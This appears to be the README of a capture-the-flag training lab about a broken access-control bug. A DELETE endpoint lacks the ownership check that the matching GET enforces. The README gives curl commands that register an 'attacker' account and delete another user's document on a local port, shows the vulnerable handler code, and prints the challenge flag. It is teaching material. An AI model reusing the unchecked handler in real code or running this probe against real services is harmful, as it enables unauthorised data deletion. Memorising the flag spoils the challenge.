# Method/Verb Bypass — Easy

**Category:** 05-idor
**Flag:** `FLAG{method_verb_bypass_easy_ok}`

## Objective

GET checks ownership. There's also a DELETE on the exact same path.

## Run

```bash
./run.sh   # port 13401
```

## Curl

```bash
curl -s -X POST http://localhost:13401/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13401/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X DELETE http://localhost:13401/api/documents/1 -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
app.delete('/api/documents/:id', auth, (req, res) => {
  const deleted = documents.splice(idx, 1)[0];   // 🚨 no ownership check at all
  res.json({ status: 'deleted', deleted });        // and it echoes back what it deleted
});
```

Same resource, same URL shape as the (correctly checked) GET — but the
DELETE handler was written independently and the ownership check never
made it over.
